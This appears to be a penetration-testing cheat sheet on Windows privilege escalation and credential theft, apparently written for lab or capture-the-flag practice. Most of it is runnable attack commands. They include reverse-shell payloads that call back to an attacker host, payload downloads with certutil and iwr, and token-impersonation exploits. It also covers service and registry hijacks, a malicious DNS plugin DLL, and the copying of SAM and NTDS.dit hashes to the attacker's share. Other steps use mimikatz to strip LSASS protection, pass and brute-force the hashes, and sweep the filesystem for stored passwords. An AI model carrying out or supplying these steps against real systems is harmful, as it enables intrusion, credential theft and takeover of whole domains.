cat C:\Windows\Panther\Unattend\Unattended.xml
```

to see all the usernames present :
```
net user
```
Check local group membership
```
whoami /groups
```
We are a member of the **Administrators** group! Confirm who else is in it:
```
net localgroup Administrators
```
Our user (`<current username`) is listed.

### ==🔴Privilege Attacks==

##### ==🔵to check current privileges==
```
whoami /priv
whoami /all
```
`State` of the Privilege should be `Enabled`

==🔴check `systeminfo` to know architecture first 32 bit or 64 bit==
```
systeminfo
```
##### ==🔵if SeImpersonatePrivilege : Disabled : ==
Full powers : 
```
https://github.com/itm4n/FullPowers
```
download : `FullPowers.exe`
run : 
```
.\FullPowers.exe
```

##### ==🔵SeDebugPrivilege : ==

Go to 
```
https://github.com/bruno-1337/SeDebugPrivilege-Exploit/releases
```
download :
```
SeDebugPrivesc.exe
```

transfer to windows victim

Go to https://www.revshells.com/
Use Reverse > windows > PowerShell #3 (Base64)
enter kali ip and port
copy the payload

start listener on kali 


Now in the victim shell : 
search all the processes : 
If in cmd : 
```
powershell -c 'ps'
```
If in powershell : 
```
ps
```
see only the last column `ProcessName` and the 3rd last column `Id` for the process ID 

If it gives error `Failed to open process` then try another process id and its process name

Identify a suitable SYSTEM-owned process, such as `lsass` or `winlogon` or  `vmtoolssd` or `smss` or `conhost` process ID
or any other try one by one

Usage
```
.\SeDebugPrivesc.exe <PID> <Copied Reverse shell>
```
you will get a listener back 
you should get shell as `nt autority\system` if it's a different username , try with another process ID

now again add user to admin and dump hashes
you can check in your previous shell by `whoami` to see which user to add to admins

##### ==🔵SeImpersonate/SeAssignPrimaryToken Privilege==

###### ==🔵GodPotato : ==
```
https://github.com/BeichenDream/GodPotato
```
download the net4 version (try all versions if one does not work)
upload a reverse shell also to same folder as God Potato
Then from the Windows LOCAL SERVICE shell:
```
.\GodPotato-NET4.exe -cmd reverse.exe
```
start listener 
well get rev shell back
###### ==🔵PrintSpoofer (Windows 10/Server 2016 1607, Server 2019)==

Windows 10/Server 2016 1607, Server 2019

download from 
```
https://github.com/itm4n/PrintSpoofer/releases/tag/v1.0
```
download PrintSpoofer32.exe or PrintSpoofer64.exe
```
systeminfo
```
If error : try for both print spoofer 32 bit and 64 bit according to your need
transfer to windows
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/PrintSpoofer64.exe -o PrintSpoofer64.exe
```
on windows , get reverse shell also from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/reverse.exe -o reverse.exe
```
start listener on kali : 
```bash
rlwrap -f . nc -lvnp 4444
```
run print spoofer 
```
PrintSpoofer64.exe -c reverse.exe -i
```
we get rev shell back 
if we didn't wanted a call back to our listener using a reverse shell
we could have gotten system in same shell as well
```
PrintSpoofer64.exe -c "C:\Windows\System32\cmd.exe" -i
```
###### ==🔵Juicy Potato (Windows 7/8/10 ; Server 2008/2012/2016) : ==

Windows 7, Windows 10/Server 2016 1803
If its Windows 7 / Server 2008 R2 - x86 / 32-bit

search on google for - "juicy potato 32 bit github"
download : `Juicy.Potato.x86.exe` , rename if necessary
```
https://github.com/ivanitlearning/Juicy-Potato-x86/releases

https://github.com/ohpe/juicy-potato/releases
# x64 version
```

transfer to windows : 
```
python3 -m http.server 8000
```
Windows get file : 
```
certutil -f -urlcache http://10.10.14.138:8000/JuicyPotato.exe JuicyPotato.exe
```

now we make a reverse shell 
For 32 bit x86 architecture : 
```
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.138 LPORT=4444 -f exe -o reverse.exe
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
start python server on kali : 
```
python3 -m http.server 8000
```
transfer to windows
```
certutil -f -urlcache http://10.10.14.138:8000/reverse.exe reverse.exe
```

now run the juicy potato 
REMEBER TO CHANGE THE "CLSID" AS PER VERSION OF WINDOWS
```
.\JuicyPotato.exe -t * -p "C:\Users\Public\reverse.exe" -l 4444 -c {6d18ad12-bde3-4393-b311-099c346e6df9}
```
we get reverse shell back 
if the exploit is not working , change CLSID as per version of windows for the exploit to work 
```
https://github.com/ohpe/juicy-potato/tree/master/CLSID
# https://github.com/ohpe/juicy-potato/tree/master (CLSID folder)
#see last column it should be nt authority\system
```
###### ==🔵RoguePotato : ==
Windows Server 2019 1809 -
download `RoguePotato.zip` from 
```
https://github.com/antonioCoco/RoguePotato
https://github.com/antonioCoco/RoguePotato/releases/tag/1.0
```
we not transfer it to windows 
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/RoguePotato.exe -o RoguePotato.exe
```
Set up a socat redirector on Kali, forwarding Kali port 135 to port 9999 on Windows:
```
sudo socat tcp-listen:135,reuseaddr,fork tcp:<victim windows IP>:9999
```
run it it wont give any output
now well transfer a reverse shell also to same folder of rogue potato 
star listener on kali
```
rlwrap -f . nc -lvnp 4444
```
on windows run rogue potato 
```
RoguePotato.exe -r <kali ip> -e reverse.exe -l 9999
```
we get a rev shell back 

##### ==🔵SeTakeOwnership==

we take ownership of utilman
```
takeown /f C:\Windows\System32\utilman.exe
```
confirm check who is the owner : 
```
powershell (Get-Acl "C:\windows\system32\utilman.exe").Owner
```
now give access of utilman to our user
```
icacls C:\Windows\System32\Utilman.exe /grant <username>:F
```
we saw from owner command , our username , so 
```
icacls C:\Windows\System32\Utilman.exe /grant THMTakeOwnership:F
```

now we make a reverse shell and transfer it to windows 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
start python server on kali : 
```
python3 -m http.server 8000
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
if you want in current directory : 
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```

now well replace our reverse shell with the utilman 
```
copy reverse.exe C:\windows\system32\utilman.exe
```
overwrite : yes

now we trigger utilman
from start windows menu > user round icon > lock 
now click on ease of access button 
after clicking we will get reverse shell back
##### ==🔵SeBackup/SeRestore Privilege (BUILTIN\Backup Operators) :==

| Check                           | Local SAM command       | Domain NTDS command     |
| ------------------------------- | ----------------------- | ----------------------- |
| `BUILTIN\Backup Operators`      | ✅ Helpful               | ✅ Helpful               |
| `SeBackupPrivilege` Enabled     | ✅ Helpful               | ✅ Helpful               |
| `SeRestorePrivilege` Enabled    | ⚪ Not strictly required | ⚪ Not strictly required |
| `Fusion-DC` (domain controller) | ⚪ Not required          | ✅ Relevant              |
|                                 |                         |                         |
If `hostname` command returned Machine-DC, so you're on the machine where the domain database is expected to reside.
###### ==🔴(To Get Local Admin Hash)(only for local users)==

we take out SAM and SYSTEM from registry directly
and then well save it locally in our documents
```
reg save hklm\sam sam
reg save hklm\system system
```
now well transfer these back to our kali 

If you are in a winrm session , you can download directly now 
```
download sam
download system
```

On Kali start SMB server : 
```
impacket-smbserver share . -smb2support
```
On windows transfer files : 
```
copy sam \\10.10.14.63\share\sam
copy system \\10.10.14.63\share\system

# ex. copy windows.txt \\192.168.131.128\share\windows.txt
```

now we dump these files
```
impacket-secretsdump -sam sam -system system LOCAL
```
we get admin hash
```
Format: RID : LM hash : NT hash
```
NOW PASS THE HASH FROM HERE
login using winrm/rdp using the hash itself

OR
crack hash
REMEMBER TO ADD IN LAST : 
```
--format=nt
```

###### ==🔴(If you are on DC machine)(for all domain users)(To Get Domain Admin Hash : depends on machine name if it has -DC in name or not)(use `hostname` command)==

```
hostname
```

on kali :
```
gedit viper.dsh
```
paste in the file :
```
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
```
convert file viper.dsh to DOS format :
```
unix2dos viper.dsh
```

on windows :
switch directory :
```
cd c:\windows\tasks
```
upload
```
upload viper.dsh

#make sure the `viper.dsh` file is in the same directory from which you have used `winrm` to login to the user
```
let it complete

on windows run one by one :
```
diskshadow /s viper.dsh
robocopy /b x:\windows\ntds . ntds.dit
reg save hklm\system c:\windows\tasks\system
reg save hklm\sam c:\windows\tasks\sam
```

Now download it back to kali from the same win-rm session :
run one by one :
```
download ntds.dit
download system
download sam
```
OR
on kali :
```
impacket-smbserver share ./ -smb2support -user test -pass ''
```
on windows :
connect to share
```
net use \\<KALI IP>\share /user:test
```
press enter for blank password
copy everything
```
copy sam, ntds.dit, system \\<KALI IP>\share
```

on kali :
```
impacket-secretsdump -ntds ntds.dit -system system -sam sam LOCAL
```
NOTICE THE OUTPUT WILL HAVE 2 PARTS :
```
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# This hash belongs to the local Administrator account on that Windows machine.


[*] Reading and decrypting hashes from ntds.dit
# This hash belongs to the domain Administrator account in `fusion.corp`.
```

Pass the hash from here for domain admin
or crack hash
REMEMBER TO ADD IN LAST : 
```
--format=nt
```

### ==🔴Group Memberships : ==

##### ==🔵Group : BUILTIN\Backup Operators (SeBackup/SeRestore Privilege) :==

| Check                           | Local SAM command       | Domain NTDS command     |
| ------------------------------- | ----------------------- | ----------------------- |
| `BUILTIN\Backup Operators`      | ✅ Helpful               | ✅ Helpful               |
| `SeBackupPrivilege` Enabled     | ✅ Helpful               | ✅ Helpful               |
| `SeRestorePrivilege` Enabled    | ⚪ Not strictly required | ⚪ Not strictly required |
| `Fusion-DC` (domain controller) | ⚪ Not required          | ✅ Relevant              |
|                                 |                         |                         |
If `hostname` command returned Machine-DC, so you're on the machine where the domain database is expected to reside.
###### ==🔴(To Get Local Admin Hash)(only for local users)==

we take out SAM and SYSTEM from registry directly
and then well save it locally in our documents
```
reg save hklm\sam sam
reg save hklm\system system
```
now well transfer these back to our kali 

If you are in a winrm session , you can download directly now 
```
download sam
download system
```

On Kali start SMB server : 
```
impacket-smbserver share . -smb2support
```
On windows transfer files : 
```
copy sam \\10.10.14.63\share\sam
copy system \\10.10.14.63\share\system

# ex. copy windows.txt \\192.168.131.128\share\windows.txt
```

now we dump these files
```
impacket-secretsdump -sam sam -system system LOCAL
```
we get admin hash
```
Format: RID : LM hash : NT hash
```
NOW PASS THE HASH FROM HERE
login using winrm/rdp using the hash itself

OR
crack hash
REMEMBER TO ADD IN LAST : 
```
--format=nt
```

###### ==🔴(If you are on DC machine)(for all domain users)(To Get Domain Admin Hash : depends on machine name if it has -DC in name or not)(use `hostname` command)==

```
hostname
```

on kali :
```
gedit viper.dsh
```
paste in the file :
```
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
```
convert file viper.dsh to DOS format :
```
unix2dos viper.dsh
```

on windows :
switch directory :
```
cd c:\windows\tasks
```
upload
```
upload viper.dsh

#make sure the `viper.dsh` file is in the same directory from which you have used `winrm` to login to the user
```
let it complete

on windows run one by one :
```
diskshadow /s viper.dsh
robocopy /b x:\windows\ntds . ntds.dit
reg save hklm\system c:\windows\tasks\system
reg save hklm\sam c:\windows\tasks\sam
```

Now download it back to kali from the same win-rm session :
run one by one :
```
download ntds.dit
download system
download sam
```
OR
on kali :
```
impacket-smbserver share ./ -smb2support -user test -pass ''
```
on windows :
connect to share
```
net use \\<KALI IP>\share /user:test
```
press enter for blank password
copy everything
```
copy sam, ntds.dit, system \\<KALI IP>\share
```

on kali :
```
impacket-secretsdump -ntds ntds.dit -system system -sam sam LOCAL
```
NOTICE THE OUTPUT WILL HAVE 2 PARTS :
```
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# This hash belongs to the local Administrator account on that Windows machine.


[*] Reading and decrypting hashes from ntds.dit
# This hash belongs to the domain Administrator account in `fusion.corp`.
```

Pass the hash from here for domain admin
or crack hash
REMEMBER TO ADD IN LAST : 
```
--format=nt
```
##### ==🔵Group : BUILTIN\Server Operators :==

Check if you have membership in `Server Operators` : (using `whoami /all`)
```
BUILTIN\Server Operators 
```
run :
```
services
```
these are the binaries we can replace with a malicious one 
```
sc.exe qc <Service name from the service column>
```
it should be under `LocalSystem`
```
SERVICE_START_NAME : LocalSystem
```

Now transfer netcat to windows
Download 64 bit netcat (if required then download 32 bit x86 netcat) :
```
https://github.com/int0x33/nc.exe/
```
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
certutil -f -urlcache http://192.168.142.71:8000/nc64.exe nc64.exe
```

replace the service binary with our reverse shell
```
sc.exe config <Service name from the service column> binPath="C:\Users\j.rock\Documents\nc64.exe -e cmd.exe <KALI IP> 4444"
```
start listener :
```
rlwrap -cAr nc -lvnp 4444
```

now stop the service
```
sc.exe stop <Service name>
```
start the service again
```
sc.exe start <Service name>
```
we get reverse shell on our listener

##### ==🔵Group : \DnsAdmins group==

The `DnsAdmins` group has the ability to specify that the DNS Server service loads a plugin DLL. We create a malicious DLL that will be loaded by the DNS Server service:

make a reverse shell `.dll`
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.63 LPORT=443 -f dll -o rev.dll
```

use `impacket-smbserver` to host the DLL on our Kali machine and then load it from there.
We start a SMB server on our Kali machine to serve the `rev.dll` file:
```
sudo impacket-smbserver share .
```

We should now configure the DNS Server to load our malicious DLL and restart the DNS service.
on windows : 
run one by one :
```
dnscmd.exe /config /serverlevelplugindll \\10.10.14.63\share\rev.dll
sc.exe \\127.0.0.1 stop dns
sc.exe query dns (MAKE SURE ITS IN STOPPED STATE FIRST)
sc.exe \\127.0.0.1 start dns
sc.exe query dns (MAKE SURE ITS IN RUNNING STATE FIRST)
# <IP> HERE IS KALI IP
```

Load the malicious DLL into the DNS Server:
on windows :
```
dnscmd.exe /config /serverlevelplugindll  \\10.10.14.63\share\rev.dll
# <IP> HERE IS KALI IP
```

Stop the DNS service:
on windows :
```
sc.exe \\127.0.0.1 stop dns
```

Now, we listen on our Kali machine to catch the reverse shell using
```
nc -lvnp 443
```

Start the DNS service, and we should receive a reverse shell:
on windows :
```
sc.exe \\127.0.0.1 start dns
```
we get reverse shell back

##### ==🔵Group : \LAPS_Readers==

Local Administrator Password Solution (LAPS) manages local administrator passwords on Windows computers. Depending on the LAPS version and configuration, passwords can be stored in Active Directory attributes and retrieved by accounts authorized to read them.

Retrieve the LAPS password
From Kali, use NetExec to authenticate to LDAP and query LAPS information:
```
nxc ldap "<DC IP>" \
  -d timelapse.htb \
  -u svc_deploy \
  -p 'E3R$Q62^12p7PLlC%KWaxuaV' \
  -M laps
```
Now Login with the new password and username as "Administrator"


An alternative on compatible Impacket installations is:
```
impacket-GetLAPSPassword \
  -dc-ip "$TARGET_IP" \
  'timelapse.htb/svc_deploy:<PASSWORD>'
```
Replace `<PASSWORD>` with the recovered service-account password.



### ==🔵PowerUp.ps1 :==

##### ==🟢Setup==

Run `PowerUp.ps1` to look for privilege escalation vectors
```
https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1
```
Start server on kali : 
```
python3 -m http.server 8000
```
Windows get file : 
```
certutil -f -urlcache http://192.168.49.124:8000/PowerUp.ps1 PowerUp.ps1
```
switch to PowerShell :
```
powershell
```
If in evil-wrm :
check current folder permissions first
```
icacls .
```
if no permissions , switch to some other folder
upload : 
```
upload PowerUp.ps1
```
run :
```
. .\PowerUp.ps1; Invoke-AllChecks
```

##### ==🟢unquoted service paths ; service executable and argument permissions ; seshutdown privilege==

in powershell : 
```
icacls Full path of binary 
# C:\Program Files\Common Files\Services\Service Helper\svchosthelper.exe
OR 
get-acl <full path>
```
Check if `built in users` have `Full access`

enumerate the details of the service : 
```
sc.exe qc <ServiceName: WinMonSvc>
```

----

Look for services which have
```
ModifiableFilePermissions : Write attributes
start name : local system
```
OR
if you have 
```
seshutdown privilege
```
and also have : 
```
start type = demand start
service_start_name = local system
```
you can replace the service binary with something malicious and restart the machine

try to start
```
sc.exe stop  <ServiceName: WinMonSvc> 
sc.exe start <ServiceName: WinMonSvc> 
```
see if you have permissions or not

---

make reverse shell : 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
transfer to windows 

start listener : 
```
rlwrap nc -lvnp 443
```

see if we can replace the service binary with our reverse shell 
```
copy reverseshell.exe "C:<binary path>\keep original.exe name only in last"
```

if it has : 
```
START_TYPE = autostart
```
that means the service will auto start on startup , so we restart the machine
in powershell : 
```
restart-computer
```
remember to keep listener running to get reverse shell
wait for sometime to get reverse shell

##### ==🟢AlwaysInstallElevated==

Enumerate : 
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer

reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```
For BOTH Registry keys : 
`AlwaysInstallElevated` must be set to `1` (`0x1`) 
`DisableMSI`  should be set  to `0` (`0x0`)  i.e False so we can execute our `.msi`

now well make a reverse shell of `.msi`
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f msi > reverse.msi
```
enter our kali ip and port
start python server on kali : 
```
python3 -m http.server 8000
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.msi reverse.msi
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
run the msi
```
.\reverse.msi
#if 1st one doesnt work , use : 
# msiexec /quiet /qn /i reverse.msi
```
well get a reverse shell back 

### ==🔵PrivescCheck (if in winrm powerup doesn't work) :==

#### ==🟢Change the Service Executable path ==

Or see Windows privelege escalation > Service Abuse > Method 2 : Change the Service Executable path 

-----

Download from releases : 
```
https://github.com/itm4n/PrivescCheck/releases
```
Download : 
```
PrivescCheck.ps1
```

run : 
in powershell
```
iex;Invoke-PrivescCheck
```

Do ctrl+F
```
Severity: High
```
scroll above it , there will be the service name

run : 
```
(sc.exe sdshow <SERVICE NAME>|convertfrom-sddlstring).DiscretionaryAcl
OR 
sc.exe sdshow WSearch
```
see if it has 
```
Everyone: AccessAllowed
```

now transfer netcat to this location : `C:\windows\tasks\nc.exe`
then : 
```
sc.exe config <SERVICE NAME> binpath= "C:\windows\tasks\nc.exe -e powershell.exe 10.0.0.13 443"
```

on kali : 
```
nc -lvnp 443
```

Check again if the binary path name is modified or not
```
sc.exe qc <SERVICE NAME>
```

Check if it is stopped or running
```
sc.exe query <SERVICE NAME>
```
if stopped :
```
sc.exe start <SERVICE NAME>
```

dump hashes from here now 

-----------

OR 

YOU CAN RUN : 

```
accesschk64.exe /accepteula -uwqvc <SERVICE NAME>
```
And if it gives RW Everyone

continue the steps above 
from 
```
now transfer netcat to this location : `C:\windows\tasks\nc.exe`
then : 
```

#### ==🟢Weak Registry Permissions (changing path of executable in registry)==

OR USE Winpeas : 
See Windows privilege escalation > Registry Attacks > Weak Registry Permissions (changing path of executable in registry)

----

OR use `PrivescCheck` :
Severity : High

TA0004
Name : Services : Registry permissions 

Modifiable path : `<has a registry path>`

----

now we get details about this service in registry for full `ImagePath`
```
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\regsvc
```

we check for our permissions on the path :
switch to PowerShell
```
Get-Acl -Path "HKLM\System\CurrentControlSet\services\regsvc" | fl
```
Look for `Access : NT AUTHORITY\INTERACTIVE Allow  FullControl`

now we make a reverse shell 
switch to :temp folder on windows :
```
cd C:\temp or tasks
or c:\windows\tasks or temp
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```

now we modify the original registry path so that the service loads our reverse shell
```
reg add HKLM\System\CurrentControlSet\services\regsvc /v ImagePath /d "C:\temp\reverse.exe" /f
```

now we check if we start this service ourself or not 
```
sc qc regsvc
```
also check `BINARY_PATH_NAME` here to see if path changed or not
if it says `START_TYPE : DEMAND_START` , we can start it manually
or if it says `START_TYPE : AUTO_START` and we have SeShutdown privilege , we can restart the machine and get shell

start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```

we start the service now 
```
sc start regsvc
```
we get a shell back 




### ==🔵Winpeas :==

transfer winpeas to windows
on kali :
```
python3 -m http.server 80
```
on windows :
```
wget 10.10.14.63/winPEASx64.exe -o winPEASx64.exe
```
it will take up some time to receive

==🔴Look for :==
1. ==🔴Looking for AutoLogon credentials==

### ==🔴Dump All Hashes Remotely : ==

==🔴requires admin system shell==

==🟡add your existing username which you already have credentials of to the administrator group==
```
net localgroup administrators <USERNAME> /add

#to clean up after full compromise is done : 
#net localgroup administrators <USERNAME> /del
```
Check if it says `pwned!` now or not:
```
netexec smb iplist.txt -u 'hclarke' -p 'Cuba-libre72'
```

==🔴also instead of a single ip here replace it with the ip list==
```
iplist.txt
```

==🔴PAY ATTENTION TO THE USERS WHICH YOU HAVE NOT YET SEEN
CHECK IN BLOODHOUND IF THEY ARE DOMAIN ADMINS OR NOT==
Remember : 
```
DOMAIN NAME\administrator
```
If you find the administrator in this format , it's the domain admin
see if you get any DC user like :
```
HACK-ACADEMY.LOCAL/price
```

==🟡Remember to dump all 3 : sam , lsa , lsass all Because all can have different credentials==

==🔴**Dump SAM - requires local admin==**
==🔴use the ip here of the machine you are admin on ==
```
netexec smb iplist.txt -u 'user1' -p 'Password1!' --sam

netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' --sam | fgrep -v '[' | awk -F: '{print $4}' | tee dumped_hashes.txt
```
crack (only if needed) :
```
john --wordlist=/usr/share/wordlists/rockyou.txt --format=nt hash.txt
```

==🔴**Dump LSASS - requires local admin**==
```
netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' -M nanodump
TRY BOTH OF THESE ABOVE AND BELOW
netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' -M lsassy

netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' -M nanodump | fgrep -v '[' | awk -F: '{print $2}' | tee -a dumped_hashes.txt
```

==🔴**Dump LSA (cache) - requires local admin (mscash requires cracking)** (IMP)==
```
impacket-secretsdump Administrator:<password>@192.168.124.206

OR 

netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' --lsa

RUN THIS ALSO : 
TO CHECK WHAT ALL HASHES WE GOT OF THE USERS ON THE DOMAIN CONTROLLER : 

netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' --lsa | awk '{print $5}' | fgrep '/' | tee mscash_hashes

THEN CRACK THOSE HASHES, COMMAND IS BELOW

netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' --lsa secdump
```
**Cracking mscash (since you cannot relay this hash):** (copy full hash from the domain name till end `:`)
```
john --wordlist=/usr/share/wordlists/rockyou.txt --format=mscash2 mscash_hashes 
```
let it do , it will make around 30 minutes
If you do it on main host and not kali it'll also be much quicker.

If you had earlier also cracked the hash and john is not cracking it now , remove last log
```
gedit ~/.john/john.pot
#and remove everything from here
```

---

==🔴**Dump NTDS.dit - Requires domain admin or local admin on Domain Controller==**
do dump all hashes of all the users in the domain
```
netexec smb <DC IP> -u 'administrator' -p 'Password1!' --ntds
```
or can use `-H <NT HASH>`
OR
```
netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' -M ntdsutil | fgrep -v '[' | awk -F: '{print $4}' | tee -a dumped_hashes.txt
```

------

==🔴ALTERNATIVE FOR LSASS USING MIMIKATZ , IT NETEXEC DOESN'T WORK FOr LSASS==

we download mimikatz from 
https://github.com/ParrotSec/mimikatz/blob/master/x64/mimikatz.exe

we will use mimikatz
```
.\mimikatz.exe
privilege::debug
```
run : 
```
sekurlsa::logonpasswords
```

we might get password of DC in plain text : 
```
         * Username : AFC-RICHMOND\administrator
         * Domain   : AFCR-DC
         * Password : IloveTedLasso2023!
```


if you get this error : `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)` 
Then : 
download `mimidrv.sys` and `mimilib.dll` also to same folder of mimikatz `mimikatz.exe` (https://github.com/ParrotSec/mimikatz/tree/master/x64)

load some drivers in mimikatz which will remove LSA protection from LSASS
```
mimikatz # !+
```
remove protection
```
!processprotect /process:lsass.exe /remove
```
run : 
```
mimikatz # sekurlsa::logonpasswords
```

----

**Clean up creds:**
```
awk 'NF {print $1}' dumped_hashes.txt | sort | uniq | tee unique_hashes.txt
```

**Get userlist of all users in the domain:**
```
netexec smb 10.10.175.62 -u 'user1' -p 'Password1!' --rid-brute | grep -i 'sidtypeuser' | awk '{print$6}' | cut -d '\' -f2 | tee users.txt
```

**Bruteforce all hashes against all users(check every cred you have against every relevant protocol available):**
```
netexec smb 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success

netexec winrm 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success

netexec ldap 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success

netexec wmi 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success
```

-------
##### Get shell:

**Over SMB:**
```
impacket-psexec corp.local/Administrator@10.10.175.62 -hashes :bd839bd6be092b794013e25068820d15
```

**Over WINRM:**
```
evil-winrm -u Administrator -H 'bd839bd6be092b794013e25068820d15' -i 10.10.175.62
```

**Over RPC:**
```
impacket-wmiexec corp.local/Administrator@10.10.175.62 -hashes :bd839bd6be092b794013e25068820d15
```

### ==🔵Powershell History==

switch to PowerShell : 
```
PowerShell
```

---

**Check the PowerShell history location**
Run this inside your Evil-WinRM session:
```
(Get-PSReadlineOption).HistorySavePath
```
This command tells you where the current user's command history is stored.

**Try the expected history file**
```
type C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ServerRemoteHost_history.txt
```
Your output:
```
Cannot find path ... because it does not exist.
```
This means that particular file was not present. It does not mean PowerShell history was unavailable.

Navigate to the PSReadLine directory
```
cd C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
```
Check its contents:
```
dir
```
the relevant file was named `ConsoleHost_history.txt`, not `ServerRemoteHost_history.txt`.

Read the command history
```
type ConsoleHost_history.txt
```
Or:
```
Get-Content ConsoleHost_history.txt
```
recorded output:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
C:\users\support\admintool.exe cmd

shutdown /r /t 7
```
This is the important discovery.
The first command shows that someone previously executed:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
```
The value `hghgib6vHT3bVWf` was supplied as an argument to AdminTool.

Check the backup history file
```
type ConsoleHost_history.txt.1
```
Output:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
C:\users\support\admintool.exe cmd
```
This confirmed that the same command appeared in another saved history file.

Use the discovered credential on MS02
From your Kali terminal, you then tried the discovered value against MS02:
```
evil-winrm -i 10.10.143.154 -u Administrator -p 'hghgib6vHT3bVWf'
```
Verify the account:
```
whoami
```
You obtained Administrator access to MS02.

----

LOOK FOR `PSCredential ('svc_deploy', $p)` THE FIRST ONE IN BRACKETS WILL BE THE USERNAME
```
cat C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

run : 
```
Get-ChildItem C:\ -Recurse -File -Force -ErrorAction SilentlyContinue |
    Where-Object {
        $_.FullName -match 'transcript|history|ConsoleHost_history'
    } |
    Select-String -Pattern 'password|passwd|pwd|credential|net use|ConvertTo-SecureString|PSCredential' `
        -CaseSensitive:$false -ErrorAction SilentlyContinue
```
IN THE `-Pattern` you can also add the usersnames you find by going to the `cd C:\Users\` folder

This powershell oneliner aims to find hidden files that may contain credentials of any users on the host. It’ll take some minutes to complete, so you can do this after PowerUp and Winpeas. It can find credentials those scripts doesn’t always pick up, so it’s worthwhile to check. Simply append the users you’d like to check for at the end of the script. This is important so you hopefully catch credentials that’s related to that user. The script also checks hidden files. Example of how it may look like if you just look for these 3 users. I recommend checking for all domain users, or at least all non-default users on the host:
```
Get-ChildItem -Path C:\\ -Recurse -Force -Include *.config,*.ini,*.xml,*.bak,*.txt,*.ps1,*.log,*.json,*.yml,*.yaml,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows' } | Select-String -Pattern "pwd=", "password=", "username=", "user=", "pass=", "ryan", "abigail", "melanie"
```

If you get too much output you can easily exclude specific directories or extensions you don’t want as part of the output like so:
```
Get-ChildItem -Path C:\\ -Recurse -Force -Include *.xml,*.bak,*.txt,*.ps1,*.log,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows|C:\\Program Files\\|C:\\Programdata\\' } | Select-String -Pattern "pwd=", "password=", "username=", "user=", "pass=", "ryan", "abigail", "melanie"
```

If you’re running with cmd you can also wrap the command inside powershell -C like so:
```
powershell.exe -c "Get-ChildItem -Path C:\\ -Recurse -Force -Include *.config,*.ini,*.xml,*.bak,*.txt,*.ps1,*.log,*.json,*.yml,*.yaml,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows\\' } | Select-String -Pattern 'pwd=', 'password=', 'username=', 'user=', 'pass=', 'ryan', 'abigail', 'melanie'"
```
It recursively checks the content of all files of the filesystem and excludes the paths you specify with -notmatch, so give it some time to run.

### ==🔵Scheduled Tasks==

##### ==🔴Method 1 :==

use CMD:
Check all scheduled tasks : 
```
powershell -c "Get-ScheduledTask | where {$_.TaskPath -notlike '\Microsoft*'} | Format-Table TaskName,TaskPath,State"
```
If already in powershell : Remove the `powershell -c "` and the ending `"`
Note , Uncommon `TaskName` like `backupsvcweb` which is non default

Inspect `BackupSvcWeb`
```
schtasks /query /tn "backupsvcweb(this is task name)" /V /FO LIST
```
SEE THESE FIELDS : 
```
Task to Run:       "C:\\ProgramData\\BackupSvc\\decoy-web.ps1"
Run as User:       SYSTEM
Schedule Type:     At system startup
```
The important details are that the task runs as SYSTEM and executes at system startup.

Examine the script
In PowerShell:
```
cat C:\ProgramData\BackupSvc\decoy-web.ps1
```
Inspect the file permissions
```
get-acl C:\ProgramData\BackupSvc\decoy-web.ps1 | fl
OR
icacls C:\ProgramData\BackupSvc\decoy-web.ps1
```
```
BUILTIN\Users:(M)
```
